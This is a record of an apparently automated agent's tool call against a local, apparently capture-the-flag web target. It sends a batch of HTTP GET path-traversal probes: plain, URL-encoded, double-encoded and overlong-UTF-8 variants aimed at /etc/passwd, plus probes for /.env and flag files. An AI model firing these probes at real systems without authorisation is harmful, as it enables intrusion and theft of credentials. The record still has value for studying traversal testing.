# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s, 测试Apache层面URI路径遍历变体和CGI边界","directly_call_identifier":"apache_uri_traversal_cgi_probe","directly_call_tool_name":"batch_do_http_request","directly_call_tool_params":{"base-url":"http://127.0.0.1:32798","concurrent":8,"delay-seconds":0,"https":"no","max-body-size":1024,"method":"GET","paths":"\u003c|TOOL_PARAM_paths_rxTA|\u003e\n/../etc/passwd\n/./etc/passwd\n/%2e%2e/etc/passwd\n/%2e%2e%2fetc/passwd\n/..%2f/etc/passwd\n/var/www/html/post.php\n/cgi-bin/\n/cgi-bin/test\n//post.php\n//post.php?id=EternalBlue\n/post.php/.?id=EternalBlue\n/post.php..;/\n/..%252f..%252fetc/passwd\n/%c0%ae%c0%ae/etc/passwd\n/flag\n/flag.txt\n/.env\n\u003c|TOOL_PARAM_paths_END_rxTA|\u003e","redirect-times":0,"timeout":10}}
```

